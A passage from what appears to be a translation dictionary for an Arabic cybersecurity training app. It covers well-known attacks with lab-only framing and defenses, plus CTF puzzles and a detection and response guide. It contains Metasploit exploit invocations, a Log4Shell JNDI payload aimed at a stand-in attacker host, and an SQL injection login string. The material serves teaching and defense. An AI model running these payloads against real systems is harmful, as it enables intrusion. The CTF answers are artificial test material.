مصرح لك رسميًا تختبرها. تطبيق نفس الأوامر على أجهزة ناس تانية جريمة، حتى لو نيتك التعلم.": "Everything here should only be practiced on your own lab machines (like Metasploitable) or an environment you're officially authorized to test. Using the same commands on other people's devices is a crime, even if your intention is to learn.", "إزاي تقرأ كل هجوم": "How to read each attack", "كل قسم فيه: القصة حصلت إمتى وإزاي، الأوامر اللي تعيد بيها التقنية في اللاب، وفي الآخر الدفاع عشان تفهم الصورة كاملة زي المحترفين.": "Each section includes: the story of when and how it happened, the commands to recreate the technique in the lab, and finally the defense, so you see the full picture like the pros.", "جهّز اللاب": "Prepare the lab", "اتأكد إن ماشين اللاب شغالة وبترد عليك قبل أي تطبيق": "Make sure the lab machine is running and responding before any practice", "🐛 vsftpd Backdoor — الباب الخلفي (2011)": "🐛 vsftpd Backdoor — The Backdoor (2011)", "القصة": "The story", "حد زرع باب خلفي في كود vsftpd 2.3.4 نفسه، فأي سيرفر FTP بالإصدار ده بقى مفتوح: يوزر فيه :) بيفتح شل على بورت 6200. درس: سلسلة التوريد نفسها ممكن تتخترق.": "Someone planted a backdoor in the vsftpd 2.3.4 code itself, so any FTP server running that version was wide open: a username containing :) opened a shell on port 6200. Lesson: the supply chain itself can be hacked.", "التأكد من الإصدار": "Check the version", "لازم يظهر vsftpd 2.3.4": "It should show vsftpd 2.3.4", "الهجوم بـMetasploit": "Attack with Metasploit", "وبعدين: use exploit/unix/ftp/vsftpd_234_backdoor": "Then: use exploit/unix/ftp/vsftpd_234_backdoor", "وبعدين run — هتفتح جلسة شل": "Then run — a shell session will open", "غالبًا root على طول": "Usually root right away", "الدفاع": "Defense", "حدّث البرامج من مصادر رسمية، وراقب البورتات الغريبة المفتوحة (زي 6200) على سيرفراتك": "Update software from official sources, and watch for strange open ports (like 6200) on your servers", "🪟 EternalBlue وWannaCry (2017)": "🪟 EternalBlue and WannaCry (2017)", "ثغرة في SMB بتاع ويندوز (MS17-010) اتسربت من أدوات NSA، وبعدها بشهر فيروس الفدية WannaCry ضرب 200 ألف جهاز في 150 دولة وشلّ مستشفيات بريطانيا. درس: التحديثات الأمنية مش رفاهية.": "A flaw in Windows SMB (MS17-010) was leaked from NSA tools, and a month later the WannaCry ransomware hit 200,000 devices in 150 countries and crippled hospitals in Britain. Lesson: security updates are not a luxury.", "فحص بورتات SMB": "Scan SMB ports", "SMB مفتوح هو باب الهجوم": "Open SMB is the door for the attack", "كشف الثغرة بسكربت Nmap": "Detect the vulnerability with an Nmap script", "بيقولك الجهاز مصاب ولا لأ من غير هجوم": "It tells you whether the device is vulnerable without attacking it", "الهجوم في اللاب": "The attack in the lab", "use exploit/windows/smb/ms17_010_eternalblue وبعدين set RHOSTS {IP} ثم run": "use exploit/windows/smb/ms17_010_eternalblue, then set RHOSTS {IP}, then run", "حدّث ويندوز، واقفل SMBv1، وما تعرضش بورت 445 على النت أبدًا": "Update Windows, disable SMBv1, and never expose port 445 to the internet", "ثغرة في مكتبة Log4j بتاعة جافا خلت أي مدخل يتلوج (زي اسم مستخدم) يقدر ينفذ كود عن بعد. ضربت ملايين السيرفرات لأن المكتبة موجودة في كل حتة. أخطر ثغرة في سنين.": "A flaw in the Java Log4j library let any logged input (like a username) execute code remotely. It hit millions of servers because the library is everywhere. The most dangerous vulnerability in years.", "فكرة الهجوم": "The idea behind the attack", "المهاجم بيكتب نص شكله ${jndi:ldap://attacker/a} في أي خانة، والسيرفر بيروح يجيب كود من بره وينفذه": "The attacker writes text like ${jndi:ldap://attacker/a} in any field, and the server goes and fetches code from outside and runs it", "فحص خدمة ويب في اللاب": "Scan a web service in the lab", "اعرف السيرفر شغال بإيه الأول": "First find out what the server is running", "تجربة الطلب في اللاب": "Try the request in the lab", "على سيرفر لاب مصاب بس، ولاحظ اللوجز عندك": "Only on a vulnerable lab server, and watch your logs", "حدّث Log4j لآخر إصدار، وافلتر المدخلات، وامنع السيرفر يتصل بره من غير داعي": "Update Log4j to the latest version, filter inputs, and stop the server from connecting out unnecessarily", "غلطة في OpenSSL خلت أي حد يطلب من السيرفر حتة من ذاكرته، بما فيها كلمات مرور ومفاتيح تشفير. ثلثين مواقع النت كانت مصابة.": "A bug in OpenSSL let anyone request a chunk of the server's memory, including passwords and encryption keys. Two-thirds of websites were vulnerable.", "كشف الثغرة بـNmap": "Detect the vulnerability with Nmap", "على سيرفر لاب بتاعك بس": "Only on your own lab server", "حدّث OpenSSL، وغيّر الشهادات والمفاتيح بعد التحديث لأن القديمة ممكن تكون اتسربت": "Update OpenSSL, and change certificates and keys after updating because the old ones may have leaked", "ثغرة في Bash عمرها 25 سنة: متغيرات بيئة مصممة بشكل معين بتنفذ أوامر. ضربت سيرفرات ويب كتير بتستخدم CGI.": "A 25-year-old flaw in Bash: specially crafted environment variables execute commands. It hit many web servers using CGI.", "اختبار جهازك": "Test your device", "لو ظهرت VULNERABLE يبقى Bash مصاب": "If VULNERABLE appears, Bash is vulnerable", "حدّث Bash، وما تمررش مدخلات مستخدم لمتغيرات بيئة": "Update Bash, and don't pass user input into environment variables", "💉 SQL Injection — حقن قواعد البيانات": "💉 SQL Injection — Database Injection", "أشهر هجوم ويب في التاريخ: مدخل مش متفلتر بيتحول لأمر SQL. بيه اتسربت بيانات شركات كبرى زي TalkTalk وEquifax جزئيًا.": "The most famous web attack in history: unfiltered input turns into an SQL command. It leaked data from major companies like TalkTalk, and partly Equifax.", "التجربة الكلاسيكية في اللاب": "The classic test in the lab", "في خانة دخول تطبيق لاب ضعيف، جرّب: ' OR '1'='1 — لو دخلت من غير كلمة مرور يبقى مصاب": "In the login field of a weak lab app, try: ' OR '1'='1 — if you get in without a password, it's vulnerable", "فحص سيرفر الويب": "Scan the web server", "ويب + MySQL مفتوحين = سطح هجوم": "Web + MySQL open = an attack surface", "استخدم Prepared Statements دايمًا، وما تبنيش استعلامات بلصق نصوص المستخدم": "Always use Prepared Statements, and don't build queries by gluing user text together", "🔨 Brute Force — تخمين كلمات المرور": "🔨 Brute Force — Password Guessing", "هجمات كتير نجحت بس لأن كلمة المرور كانت ضعيفة أو افتراضية. فيروس Mirai (2016) عمل جيش من كاميرات وراوترات بكلمات مرور مصنع معروفة وعطّل نص النت في أمريكا.": "Many attacks succeeded simply because the password was weak or default. The Mirai malware (2016) built an army of cameras and routers with known factory passwords and took down half the internet in America.", "يوزر في كل سطر": "One username per line", "كلمة في كل سطر": "One word per line", "الهجوم على SSH اللاب": "Attack the lab SSH", "على ماشين اللاب بس": "Only on the lab machine", "كلمات مرور طويلة، قفل بعد محاولات فاشلة، ودخول بمفتاح SSH بدل كلمة المرور": "Long passwords, lockout after failed attempts, and SSH key login instead of a password", "🔓 كسر الهاشات بـJohn": "🔓 Cracking Hashes with John", "لما قاعدة بيانات تتسرب، كلمات المرور بتكون هاشات. المهاجم بيكسر الضعيفة منها أوفلاين من غير ما السيرفر يحس. عشان كده تسريب واحد بيفتح حسابات في حتت تانية.": "When a database leaks, passwords are hashes. The attacker cracks the weak ones offline without the server noticing. That's why one leak opens accounts elsewhere.", "اعمل ملف الهاش بنفسك": "Create the hash file yourself", "حط هاش تجريبي من عندك": "Put a test hash of your own in it", "الكسر بقاموس": "Crack with a wordlist", "خزّن كلمات المرور بـbcrypt أو Argon2 مع Salt، وكلمات مرور طويلة ما بتتكسرش عمليًا": "Store passwords with bcrypt or Argon2 with a Salt; long passwords are practically uncrackable", "🎭 MITM — الرجل في المنتصف": "🎭 MITM — Man in the Middle", "على شبكة محلية، المهاجم بيخدع الأجهزة إنه هو الراوتر (ARP Spoofing) فيعدي الترافيك من عنده. بيها اتسرقت جلسات وحسابات على واي فاي مفتوح.": "On a local network, the attacker tricks devices into thinking it's the router (ARP Spoofing), so traffic passes through them. Sessions and accounts were stolen this way on open Wi-Fi.", "شوف أجهزة شبكتك": "See the devices on your network", "على شبكتك انت بس": "Only on your own network", "جدول ARP قبل الهجوم": "The ARP table before the attack", "لاحظ MAC الراوتر الحقيقي": "Note the router's real MAC", "HTTPS في كل حتة بيكسر الهجوم ده، وتجنب الواي فاي المفتوح أو استخدم VPN": "HTTPS everywhere breaks this attack; avoid open Wi-Fi or use a VPN", "🌊 SYN Flood — إغراق الخدمة": "🌊 SYN Flood — Flooding the Service", "هجمات حجب الخدمة DDoS عطّلت مواقع عملاقة (GitHub 2018 وصل 1.35 تيرابت/ثانية). الفكرة: إغراق السيرفر بطلبات نصف مفتوحة لحد ما يقع.": "DDoS attacks have taken down giant sites (GitHub in 2018 reached 1.35 terabits/second). The idea: flood the server with half-open requests until it falls over.", "تجربة محدودة في اللاب": "A limited test in the lab", "على ماشين اللاب بس ولمدة قصيرة، Ctrl+C للوقف": "Only on the lab machine and for a short time; Ctrl+C to stop", "لاحظ الأثر": "Observe the effect", "الرد بيبطأ أو يقطع وقت الإغراق": "Replies slow down or drop during the flood", "SYN Cookies في الكيرنل، وRate Limiting، وخدمات حماية DDoS للمواقع الكبيرة": "SYN Cookies in the kernel, Rate Limiting, and DDoS protection services for large sites", "🐄 Dirty COW — رفع الصلاحيات (2016)": "🐄 Dirty COW — Privilege Escalation (2016)", "ثغرة في كيرنل لينكس عمرها 9 سنين خلت أي مستخدم عادي يبقى root. درس: حتى الكيرنل نفسه فيه ثغرات، والتحديث المستمر حماية.": "A 9-year-old flaw in the Linux kernel let any normal user become root. Lesson: even the kernel itself has flaws, and constant updating is protection.", "اعرف إصدار الكيرنل": "Check the kernel version", "الإصدارات القديمة قبل 2016 هي المصابة": "Old versions before 2016 are the vulnerable ones", "ملفات SUID لرفع الصلاحيات": "SUID files for privilege escalation", "أول حاجة بيدور عليها المهاجم بعد الدخول": "The first thing an attacker looks for after getting in", "صلاحيات زيادة ممكن تتحول لـroot": "Extra privileges can turn into root", "حدّث الكيرنل، وقلل صلاحيات المستخدمين وبرامج SUID على قد ما تقدر": "Update the kernel, and reduce user privileges and SUID programs as much as possible", "🕸️ Reverse Shell — الشل العكسي": "🕸️ Reverse Shell — The Reverse Shell", "بدل ما المهاجم يدخل للجهاز، الجهاز المصاب هو اللي بيتصل بالمهاجم. كده بيعدي من جدران حماية كتير لأن الاتصال طالع لبره. أساس أغلب الاختراقات الحديثة.": "Instead of the attacker connecting to the device, the infected device connects to the attacker. That way it gets past many firewalls because the connection is outgoing. The basis of most modern hacks.", "افتح مستمع على جهازك": "Open a listener on your device", "استنى الاتصال ييجي": "Wait for the connection to come in", "من ماشين اللاب اتصل": "Connect from the lab machine", "غيّر IP لعنوان جهازك انت": "Change the IP to your own device's address", "راقب الاتصالات الطالعة الغريبة، وامنع البرامج تتصل بره من غير داعي": "Monitor strange outgoing connections, and stop programs from connecting out unnecessarily", "📤 رفع Webshell": "📤 Uploading a Webshell", "لو موقع بيسمح برفع ملفات من غير تحقق، المهاجم بيرفع ملف كود بدل صورة وينفذ أوامر من المتصفح. من أقدم وأشهر طرق اختراق المواقع.": "If a site allows file uploads without validation, the attacker uploads a code file instead of an image and runs commands from the browser. One of the oldest and most famous ways to hack websites.", "فحص موقع اللاب": "Scan the lab site", "اعرف نوع السيرفر الأول": "First find out the server type", "اتحقق من نوع الملف بمحتواه مش اسمه، وخزّن المرفوعات بره مجلد الويب، وامنع تنفيذ الكود فيها": "Verify the file type by its content, not its name; store uploads outside the web folder and prevent code execution in them", "🗂️ Directory Traversal وLFI": "🗂️ Directory Traversal and LFI", "مدخل فيه ../ بيطلع بره مجلد الموقع ويقرأ ملفات النظام. بيها اتسربت ملفات إعدادات وكلمات مرور من مواقع كتير.": "Input containing ../ climbs out of the site folder and reads system files. Configuration files and passwords leaked from many sites this way.", "التجربة في اللاب": "The test in the lab", "على تطبيق لاب ضعيف بس": "Only on a weak lab app", "ما تستخدمش مدخلات المستخدم كمسارات ملفات مباشرة، واعمل قائمة بيضاء بالملفات المسموحة": "Don't use user input directly as file paths, and use a whitelist of allowed files", "أول سلاح سيبراني معروف: فيروس ضرب أجهزة طرد مركزي إيرانية ودمرها فعليًا، وانتشر بـUSB وثغرات Zero-Day. غيّر مفهوم الحرب نفسها.": "The first known cyber weapon: malware that hit Iranian centrifuges and physically destroyed them, spreading via USB and Zero-Day flaws. It changed the very concept of war.", "الدرس": "The lesson", "حتى الأنظمة المعزولة عن النت بتتضرب لو دخلها USB مجهول. العزل مش حماية كاملة.": "Even systems isolated from the internet get hit if an unknown USB gets in. Isolation is not complete protection.", "تحكم في منافذ USB، وافحص أي وسيط خارجي، واعزل شبكات التحكم الصناعي بصرامة": "Control USB ports, scan any external media, and strictly isolate industrial control networks", "مهاجمون زرعوا باب خلفي في تحديث رسمي لبرنامج إدارة شبكات، فوصلوا لآلاف الشركات والحكومات الأمريكية من باب الثقة نفسه. أخطر هجوم سلسلة توريد في التاريخ.": "Attackers planted a backdoor in an official update for network management software, reaching thousands of US companies and government agencies through trust itself. The most dangerous supply-chain attack in history.", "التحديث الرسمي نفسه ممكن يكون مخترق. الثقة العمياء في أي مورد خطر.": "The official update itself can be compromised. Blind trust in any vendor is a risk.", "راقب سلوك البرامج بعد التحديث، وقلل صلاحيات أدوات الإدارة، وافترض الاختراق دايمًا (Zero Trust)": "Monitor program behavior after updates, reduce admin tool privileges, and always assume breach (Zero Trust)", "فدية وقفت أكبر خط أنابيب وقود في أمريكا أيام، والدخول كان بكلمة مرور VPN مسربة لحساب قديم من غير تحقق بخطوتين.": "Ransomware shut down America's largest fuel pipeline for days, and entry was through a leaked VPN password for an old account with no two-factor authentication.", "حساب واحد قديم منسي + كلمة مرور مسربة = كارثة وطنية.": "One old forgotten account + a leaked password = a national disaster.", "تحقق بخطوتين على كل دخول عن بعد، واقفل الحسابات القديمة، وراقب كلمات المرور المسربة": "Two-factor authentication on all remote access, close old accounts, and monitor for leaked passwords", "🎣 التصيد والهندسة الاجتماعية": "🎣 Phishing and Social Engineering", "اختراق تويتر 2020 وحسابات مشاهير ما كانش ثغرة تقنية: مكالمات خدعت موظفين. الإنسان دايمًا الحلقة الأضعف.": "The 2020 Twitter hack of celebrity accounts wasn't a technical flaw: phone calls tricked employees. Humans are always the weakest link.", "أقوى جدار حماية ما بيحميش من موظف بيصدق مكالمة مقنعة.": "The strongest firewall doesn't protect against an employee who believes a convincing phone call.", "تحقق بخطوتين، وتدريب مستمر، وقاعدة ثابتة: ما حدش يطلب كلمة مرورك أبدًا، حتى لو قال إنه من الدعم": "Two-factor authentication, ongoing training, and a fixed rule: nobody ever asks for your password, even if they claim to be from support", "ترميز": "Encoding", "أول علم": "First Flag", "فك ترميز النص ده: ZmxhZ3tiYXNlNjRfbWFzdGVyfQ==": "Decode this text: ZmxhZ3tiYXNlNjRfbWFzdGVyfQ==", "ده Base64. جرّب: echo النص | base64 -d": "This is Base64. Try: echo <text> | base64 -d", "صياد الهيكس": "Hex Hunter", "حوّل الهيكس ده لنص: 666c61677b6865785f68756e7465727d": "Convert this hex to text: 666c61677b6865785f68756e7465727d", "كل حرفين = بايت واحد. جرّب: echo النص | xxd -r -p": "Every two characters = one byte. Try: echo <text> | xxd -r -p", "لفة 13": "13-Step Rotation", "فك الشفرة: synt{ebg13_rnfl}": "Decode the cipher: synt{ebg13_rnfl}", "كل حرف اتحرك 13 خطوة في الأبجدية (ROT13)": "Every letter was shifted 13 steps in the alphabet (ROT13)", "قيصر": "Caesar", "فك الشفرة: iodj{fdhvdu_vkliw} — الإزاحة 3": "Decode the cipher: iodj{fdhvdu_vkliw} — the shift is 3", "ارجع بكل حرف 3 خطوات لورا": "Move each letter back 3 steps", "بالمقلوب": "Backwards", "النص ده مقلوب: }sdrawkcab{galf": "This text is reversed: }sdrawkcab{galf", "اقراه من الآخر للأول، أو: echo النص | rev": "Read it from end to start, or: echo <text> | rev", "ويب": "Web", "رابط مشفر": "Encoded URL", "فك ترميز الرابط: flag%7Burl%20decoded%7D": "Decode the URL: flag%7Burl%20decoded%7D", "%7B يعني { و%20 يعني مسافة": "%7B means { and %20 means a space", "عقل ثنائي": "Binary Brain", "الباينري ده بيبدأ العلم: 01100110 01101100 01100001 01100111 وبعده {binary_brain}. اكتب العلم كامل.": "This binary starts the flag: 01100110 01101100 01100001 01100111 followed by {binary_brain}. Write the full flag.", "الأربع بايتات دول بيتهجوا flag": "Those four bytes spell flag", "كلمات مرور": "Passwords", "هاش مشهور": "Famous Hash", "الهاش ده MD5 لكلمة مرور ضعيفة مشهورة: 5f4dcc3b5aa765d61d8327deb882cf99 — هي إيه؟": "This MD5 hash is for a famous weak password: 5f4dcc3b5aa765d61d8327deb882cf99 — what is it?", "أشهر كلمة مرور ضعيفة في العالم، واسمها على اسمها": "The most famous weak password in the world, and its name says it all", "شوف كل حاجة": "See Everything", "إيه الأمر اللي يعرض كل الملفات بما فيها المخفية بالتفاصيل؟": "What command shows all files, including hidden ones, with details?", "ls مع اختيارين: واحد للتفاصيل وواحد للمخفي": "ls with two options: one for details and one for hidden files", "خلّيه يشتغل": "Make It Run", "عندك سكربت مش راضي يشتغل. إيه الأمر اللي يديله صلاحية تنفيذ؟ (اكتب الأمر من غير اسم الملف)": "You have a script that won't run. What command gives it execute permission? (Write the command without the file name)", "chmod وجنبه + وحرف التنفيذ": "chmod followed by + and the execute letter", "دوّر جوه الملفات": "Search Inside Files", "إيه الأمر اللي يبحث عن كلمة جوه كل ملفات مجلد؟ (الأمر والاختيار بس)": "What command searches for a word inside all files in a folder? (Just the command and the option)", "grep مع اختيار البحث المتداخل": "grep with the recursive search option", "ملف المستخدمين": "Users File", "إيه المسار الكامل للملف اللي فيه حسابات المستخدمين؟": "What is the full path of the file that contains user accounts?", "في /etc واسمه passwd": "It's in /etc and named passwd", "ملف الهاشات": "Hashes File", "وإيه المسار الكامل للملف اللي فيه هاشات كلمات المرور؟": "And what is the full path of the file that contains password hashes?", "اسمه على اسم الظل بالإنجليزي": "It's named after the English word for shadow", "المدير": "The Boss", "مين المستخدم صاحب أعلى صلاحيات في لينكس؟": "Who is the user with the highest privileges in Linux?", "الجذر بالإنجليزي": "'Root' in English", "شبكات": "Networking", "اقرأ الفحص": "Read the Scan", "افحص ماشين اللاب بـnmap -sV واكتب اسم وإصدار خدمة FTP زي ما هيظهر بالظبط (مثال: apache 2.2.8).": "Scan the lab machine with nmap -sV and write the FTP service name and version exactly as shown (example: apache 2.2.8).", "البورت 21، والإصدار اللي فيه الباب الخلفي المشهور": "Port 21, and the version with the famous backdoor", "إصدار سامبا": "Samba Version", "من فحص ماشين اللاب، إيه إصدار Samba اللي شغال؟ (أرقام بس)": "From the lab machine scan, what Samba version is running? (Numbers only)", "بورت 139 أو 445، والإصدار 3.0 وحاجة": "Port 139 or 445, and the version is 3.0-something", "بورت SSH": "SSH Port", "SSH بيشتغل على بورت كام افتراضيًا؟": "What port does SSH run on by default?", "رقم من خانتين، أولهم 2": "A two-digit number, starting with 2", "بورت DNS": "DNS Port", "DNS بيشتغل على بورت كام؟": "What port does DNS run on?", "رقم من خانتين، أولهم 5": "A two-digit number, starting with 5", "بورت الويب": "Web Port", "HTTP بيشتغل على بورت كام افتراضيًا؟": "What port does HTTP run on by default?", "رقم مدوّر مشهور": "A famous round number", "مورس": "Morse", "فك مورس: ..-. .-.. .- --. وبعده {morse_code}. اكتب العلم كامل.": "Decode the Morse: ..-. .-.. .- --. followed by {morse_code}. Write the full flag.", "الأربع حروف الأولى بيتهجوا flag": "The first four letters spell flag", "ثغرة JWT": "JWT Vulnerability", "في هجوم JWT مشهور، المهاجم بيغيّر خوارزمية التوقيع لإيه عشان السيرفر يقبل توقيع فاضي؟": "In a famous JWT attack, what does the attacker change the signing algorithm to so the server accepts an empty signature?", "كلمة إنجليزية معناها \"مفيش\"": "An English word meaning \"nothing\"", "📘 عقلية المدافع": "📘 Defender Mindset", "افترض الاختراق": "Assume Breach", "المحترف ما بيقولش \"أنا محمي\"، بيقول \"لو حد دخل، هعرف منين؟\" الكشف السريع بيقلل الضرر أكتر من أي جدار حماية.": "A pro doesn't say \"I'm protected\"; they say \"If someone got in, how would I know?\" Fast detection reduces damage more than any firewall.", "اعرف الطبيعي الأول": "Know Your Normal First", "مش هتعرف الغريب غير لما تعرف شكل جهازك وهو سليم: البورتات المفتوحة، المستخدمين، العمليات. سجّل الأساس ده وقارن بيه.": "You won't spot the strange until you know what your device looks like when it's healthy: open ports, users, processes. Record that baseline and compare against it.", "اللوجز هي عينيك": "Logs Are Your Eyes", "كل حاجة بتتسجل: دخول ناجح وفاشل، أوامر sudo، طلبات الويب. المهاجم اللي يمسح اللوجز بيأكد إنه كان موجود.": "Everything gets logged: successful and failed logins, sudo commands, web requests. An attacker who wipes the logs is confirming they were there.", "خطوات الاستجابة الخمسة": "The Five Response Steps", "احتواء (اعزل الجهاز) ← تحقيق (حصل إيه وإمتى) ← إزالة (نضّف السبب) ← استرجاع (رجّع الخدمة) ← دروس (اقفل الباب اللي دخلوا منه). ما تبدأش بالتنضيف قبل ما تفهم.": "Containment (isolate the device) ← Investigation (what happened and when) ← Eradication (clean up the cause) ← Recovery (restore the service) ← Lessons learned (close the door they came through). Don't start cleaning before you understand.", "👀 علامات الاختراق": "👀 Signs of Compromise", "محاولات دخول فاشلة كتير": "Many Failed Login Attempts", "مئات المحاولات من IP واحد = هجوم تخمين شغال": "Hundreds of attempts from one IP = a brute-force attack in progress", "مين دخل بنجاح": "Who Logged In Successfully", "دخول من IP غريب أو وقت غريب = علامة خطر": "A login from a strange IP or at a strange time = a danger sign", "مستخدم ما تعرفوش = اتحرك فورًا": "A user you don't recognize = act immediately", "أوامر sudo اتنفذت": "sudo Commands Were Run", "صلاحيات اتاخدت من غير ما تعرف": "Privileges were taken without your knowledge", "حسابات جديدة": "New Accounts", "حساب ما عملتوش انت = باب خلفي محتمل": "An account you didn't create = a possible backdoor", "ملفات اتعدلت قريب": "Recently Modified Files", "تعديلات نظام ما عملتهاش = تحقيق فوري": "System changes you didn't make = investigate immediately", "🔌 البورتات والاتصالات": "🔌 Ports and Connections", "كل البورتات اللي بتسمع": "All Listening Ports", "بورت ما تعرفوش بيستمع = خدمة غريبة أو باب خلفي": "An unfamiliar listening port = a strange service or a backdoor", "اتصالات طالعة دلوقت": "Outgoing Connections Right Now", "اتصال لعنوان غريب ممكن يكون Reverse Shell": "A connection to a strange address could be a Reverse Shell", "عمليات بتستهلك كتير": "Resource-Hungry Processes", "عملية مجهولة واخدة المعالج = ممكن تعدين عملات أو هجوم": "An unknown process hogging the CPU = possible crypto mining or an attack", "كل العمليات ومين مشغلها": "All Processes and Who Runs Them", "دور على أسماء غريبة أو مسارات /tmp": "Look for strange names or /tmp paths", "مهام مجدولة غريبة": "Strange Scheduled Tasks", "المهاجم بيزرع مهمة ترجع تشغله كل فترة (Persistence)": "The attacker plants a task that reruns them periodically (Persistence)", "🌐 كشف هجمات الويب": "🌐 Detecting Web Attacks", "طلبات غريبة في لوج الويب": "Strange Requests in the Web Log", "علامات SQL Injection وTraversal وLog4Shell": "Signs of SQL Injection, Traversal, and Log4Shell", "أخطاء 404 كتير من IP واحد": "Many 404 Errors from One IP", "حد بيمسح الموقع يدور على ثغرات": "Someone is scanning the site looking for vulnerabilities", "ملفات اترفعت وتنفذت": "Uploaded Files That Got Executed", "ملف كود جديد في مجلد الرفع = Webshell غالبًا": "A new code file in the upload folder = probably a Webshell", "أكتر IPs بتطلب": "Top Requesting IPs", "إغراق أو مسح من مصدر واحد": "Flooding or scanning from a single source", "🔨 كشف التخمين وإيقافه": "🔨 Detecting and Stopping Brute Force", "عدّ محاولات كل IP": "Count Attempts per IP", "مين بيخمن عليك وكام مرة": "Who is brute-forcing you, and how many times", "ثبّت fail2ban": "Install fail2ban", "بيحظر الـIP بعد محاولات فاشلة تلقائيًا": "It automatically bans the IP after failed attempts", "شوف المحظورين": "See the Banned IPs", "قائمة اللي اتحظروا من SSH": "The list of those banned from SSH", "اقفل الدخول بكلمة مرور": "Disable Password Login", "في /etc/ssh/sshd_config خلّي PasswordAuthentication no وادخل بمفتاح SSH بس — التخمين يموت": "In /etc/ssh/sshd_config, set PasswordAuthentication no and log in with an SSH key only — brute force dies", "🧱 الجدار الناري": "🧱 The Firewall", "حالة الجدار الناري": "Firewall Status", "إيه المسموح وإيه المقفول": "What's allowed and what's blocked", "فعّله واقفل اللي داخل": "Enable It and Block Incoming", "وبعدين اسمح بس باللي محتاجه": "Then allow only what you need", "اسمح بـSSH بس": "Allow SSH Only", "قاعدة واحدة واضحة بدل فتح كل حاجة": "One clear rule instead of opening everything", "شغّله": "Turn It On", "اتأكد إن SSH مسموح قبل ما تشغله عشان ما تقفلش على نفسك": "Make sure SSH is allowed before enabling it so you don't lock yourself out", "🩹 التحديثات والثغرات": "🩹 Updates and Vulnerabilities", "حدّث كل حاجة": "Update Everything", "أغلب الاختراقات من ثغرات معروفة ومتاح إصلاحها": "Most breaches come from known vulnerabilities with available fixes", "كيرنل قديم = ثغرات رفع صلاحيات معروفة": "An old kernel = known privilege-escalation vulnerabilities", "فحص أمني شامل بـLynis": "Full Security Audit with Lynis", "تقرير بنقاط الضعف وإزاي تصلحها": "A report of weaknesses and how to fix them", "فحص روتكيت": "Rootkit Scan", "يدور على أبواب خلفية وملفات معدلة": "Looks for backdoors and modified files", "🦠 لو شكيت في اختراق": "🦠 If You Suspect a Breach", "اعزل الجهاز": "Isolate the Device", "افصل الشبكة فورًا بس ما تطفيش الجهاز: الذاكرة فيها أدلة هتضيع لو طفيت": "Disconnect the network immediately, but don't power off the device: memory holds evidence that will be lost if you shut it down", "وثّق قبل ما تنضف": "Document Before You Clean", "صوّر أو احفظ النتائج: مين دخل، إيه شغال، إيه مفتوح": "Photograph or save the results: who logged in, what's running, what's open", "غيّر كلمات المرور من جهاز تاني سليم": "Change Passwords from Another Clean Device", "لو غيرتها من الجهاز المصاب، المهاجم هيشوف الجديدة": "If you change them from the infected device, the attacker will see the new ones", "ما تثقش في التنضيف بس": "Don't Trust Cleaning Alone", "بعد اختراق حقيقي، الأأمن إعادة تثبيت النظام من الصفر واسترجاع البيانات من نسخة احتياطية نظيفة": "After a real breach, the safest option is reinstalling the system from scratch and restoring data from a clean backup", "اقفل الباب اللي دخلوا منه": "Close the Door They Came Through", "حدّث، غيّر كلمات المرور، فعّل تحقق بخطوتين، وراقب اللوجز فترة بعدها": "Update, change passwords, enable two-factor authentication, and monitor the logs for a while afterward", "💾 النسخ الاحتياطي ضد الفدية": "💾 Backups Against Ransomware", "قاعدة 3-2-1": "The 3-2-1 Rule", "3 نسخ، على وسيطين مختلفين، وواحدة بره المكان (أوفلاين أو سحابة). الفدية ما تقدرش تشفر نسخة مش واصلة للجهاز.": "3 copies, on two different media, and one offsite (offline or cloud). Ransomware can't encrypt a copy it can't reach.", "نسخة من مجلد مهم": "Copy of an Important Folder", "غيّر المسار لمجلدك، وانقل النسخة بره الجهاز": "Change the path to your folder, and move the copy off the device", "جرّب الاسترجاع": "Test the Restore", "نسخة ما جربتش ترجعها = نسخة مش موجودة. جرّب كل فترة.": "A backup you've never tested restoring = a backup that doesn't exist. Test it periodically.", "لو الفدية ضربت": "If Ransomware Strikes", "ما تدفعش: الدفع ما بيضمنش فك التشفير وبيشجعهم. اعزل، بلّغ، واسترجع من النسخة الاحتياطية.": "Don't pay: paying doesn't guarantee decryption and encourages them. Isolate, report, and restore from backup.", "🎣 كشف التصيد": "🎣 Detecting Phishing", "بص على الدومين حرف حرف": "Check the Domain Letter by Letter", "المهاجم بيستخدم دومين شبه الحقيقي: paypa1 بدل paypal. حرف واحد بيفرق.": "The attacker uses a domain that looks like the real one: paypa1 instead of paypal. One letter makes a difference.", "الاستعجال علامة": "Urgency Is a Sign", "\"حسابك هيتقفل خلال ساعة\" = ضغط عشان ما تفكرش. خد وقتك واتحقق من مصدر رسمي.": "\"Your account will be closed within an hour\" = pressure so you don't think. Take your time and verify through an official source.", "ما تدخلش من لينك الإيميل": "Don't Log In from an Email Link", "افتح الموقع بنفسك من المتصفح أو التطبيق الرسمي، مش من اللينك اللي جالك.": "Open the site yourself from the browser or the official app, not from the link you received.", "تحقق بخطوتين": "Two-Factor Authentication", "حتى لو كلمة المرور اتسرقت بالتصيد، الخطوة التانية بتوقف المهاجم.": "Even if your password is stolen through phishing, the second step stops the attacker.", "📡 مراقبة الشبكة": "📡 Network Monitoring", "مين على شبكتك": "Who's on Your Network", "جهاز ما تعرفوش على شبكتك = تحقيق": "An unknown device on your network = investigate", "التقط ترافيك بورت معين": "Capture Traffic on a Specific Port", "طلبات DNS غريبة ممكن تكون تسريب بيانات": "Strange DNS requests could be data exfiltration", "MAC الراوتر اتغير فجأة = احتمال MITM": "The router's MAC suddenly changed = possible MITM", "راوتر محمي": "A Protected Router", "كلمة مرور قوية للراوتر والواي فاي (WPA2/WPA3)، واقفل WPS، وحدّث فيرموير الراوتر": "A strong password for the router and Wi-Fi (WPA2/WPA3), disable WPS, and update the router firmware", "🏋️ تدريب عملي للمدافع": "🏋️ Hands-On Defender Training", "اعمل خط أساس لجهازك": "Create a Baseline for Your Device", "سجّل الطبيعي عشان تلاحظ الغريب بعدين": "Record what's normal so you notice what's strange later", "راجع اللوجز أسبوعيًا": "Review Logs Weekly", "عدد محاولات التخمين عليك الأسبوع ده": "How many brute-force attempts hit you this week", "اختبر نفسك": "Test Yourself", "شغّل هجوم من ماشين الهجمات على اللاب، وبعدين دور على أثره في اللوجز هنا. كده بتتعلم الهجوم والدفاع مع بعض.": "Run an attack from the attacks machine on the lab, then look for its traces in the logs here. That way you learn attack and defense together."});
